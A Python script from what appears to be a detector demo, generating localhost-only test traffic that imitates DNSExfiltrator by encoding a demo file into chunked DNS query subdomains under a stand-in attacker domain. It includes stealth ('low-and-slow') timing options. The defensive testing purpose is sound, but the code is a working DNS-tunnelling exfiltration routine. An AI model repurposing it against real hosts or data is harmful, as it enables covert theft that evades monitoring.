"""
attacker.py  -  Terminal 3 of the live demo (TEST-TRAFFIC GENERATOR)
--------------------------------------------------------------------
This is a TEACHING STUB used only to test our detector. It reproduces, on a
small scale, the pattern that the public tool DNSExfiltrator produces (the same
tool the CIC-Bell-DNS-EXF-2021 dataset was built with), so we can show the
detector catching it.

Scope and safety
    * It sends ONLY to 127.0.0.1 (the monitor running on the same laptop). The
      target address is fixed and cannot be changed by a command-line option.
    * The "secret file" is a small text file inside this demo folder.
    * It performs no real data exfiltration: nothing leaves your computer.

What it shows
    A real attacker hides stolen data in the subdomain of DNS lookups:
        init.<name+size>.<domain>       announces the file
        <number>.<data-chunk>.<domain>  carries each piece
    You choose how big each chunk is (--chunk) and how slow it is (--interval),
    so you can demonstrate the "low-and-slow" case the existing method misses.

Run:   python demo/attacker.py --chunk 8 --interval 60 --speed 10
"""

import argparse
import base64
import socket
import sys
import time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
from dnswire import DEMO_HOST, DEMO_PORT, build_query   # noqa: E402

DEMO_DIR = Path(__file__).resolve().parent
SECRET = DEMO_DIR / "secret_demo_file.txt"


def chunks(text, size):
    for i in range(0, len(text), size):
        yield text[i:i + size]


def main():
    ap = argparse.ArgumentParser(description="Demo test-traffic generator (localhost only)")
    ap.add_argument("--chunk", type=int, default=8, help="characters of data per lookup (small = stealthier)")
    ap.add_argument("--interval", type=float, default=60, help="simulated seconds between lookups (large = slower)")
    ap.add_argument("--speed", type=float, default=20, help="time speed-up factor (same in all programs)")
    ap.add_argument("--domain", default="attacker-demo.net", help="the demo attacker domain (localhost only)")
    ap.add_argument("--port", type=int, default=DEMO_PORT)
    args = ap.parse_args()

    if not SECRET.exists():
        SECRET.write_text("DEMO FILE - not real data.\n" * 40)
    data = base64.urlsafe_b64encode(SECRET.read_bytes()).decode().rstrip("=")
    pieces = list(chunks(data, args.chunk))

    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    real_gap = args.interval / args.speed

    # Announce only the number of pieces, as a small subdomain (a stealthy
    # attacker keeps EVERY lookup small, so none stands out on its own).
    sock.sendto(build_query(f"init.{len(pieces)}.{args.domain}"), (DEMO_HOST, args.port))  # localhost only

    print(f"Sending '{SECRET.name}' as {len(pieces)} lookups of {args.chunk} chars, "
          f"one every {args.interval:g} s (real {real_gap:.1f} s).  Target 127.0.0.1 only.")
    for i, piece in enumerate(pieces):
        sock.sendto(build_query(f"{i}.{piece}.{args.domain}"), (DEMO_HOST, args.port))   # localhost only
        if i % 10 == 0:
            print(f"  sent piece {i + 1}/{len(pieces)}", flush=True)
        time.sleep(real_gap)
    print("Done. The whole file has been sent through DNS lookups.")


if __name__ == "__main__":
    main()
